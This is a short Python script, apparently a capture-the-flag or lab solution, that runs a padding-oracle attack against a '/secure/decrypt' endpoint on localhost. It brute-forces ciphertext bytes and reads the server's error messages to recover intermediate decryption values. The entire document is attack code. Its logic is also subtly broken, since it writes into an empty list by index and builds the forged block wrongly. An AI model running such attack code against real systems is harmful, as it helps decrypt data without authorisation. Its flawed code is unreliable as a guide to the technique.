import requests
import re
import base64


TARGET = 'http://localhost:8080'

admin_idx = 1
enc_data = 'eqlIDMc5WzAKzrfa9C6gc0jUjVfPRSrpKQQzieMbwsFIhOxjfNkzn2pyN+QXScQU4TLvBIdC7y6vY1U9Uwtb7w=='
sig = 'b03a489b8785cce33e4a104fe9084aed1449d5e0'
inter = []

# c0 7aa9480cc7395b300aceb7daf42ea073
# c1 48d48d57cf452ae929043389e31bc2c1
# c2 4884ec637cd9339f6a7237e41749c414
# c3 e132ef048742ef2eaf63553d530b5bef

raw = base64.b64decode(enc_data)
# for n in range(0, len(raw), 16):
#     print(n // 16, raw[n:n+16].hex())   # 블록 번호, 16진수
c3 = raw[48:64]

attack_enc_data = ''

for j in range(16):
    for i in range(256):
        attack_enc_data = b'\x00'*(15 - j) + bytes([i]) * (j + 1) + c3
        print(len(attack_enc_data))
        print(attack_enc_data)
        res = requests.get(TARGET + '/secure/decrypt', params={'e_data': base64.b64encode(attack_enc_data).decode(), 'token': 'test', 'sig': sig})
        r = re.findall(r'"message":"(.*?)"', res.text)
        print(i, r[0])
        if r[0] != 'ValueError':
            inter[16 - j] = bytes([i])
            break
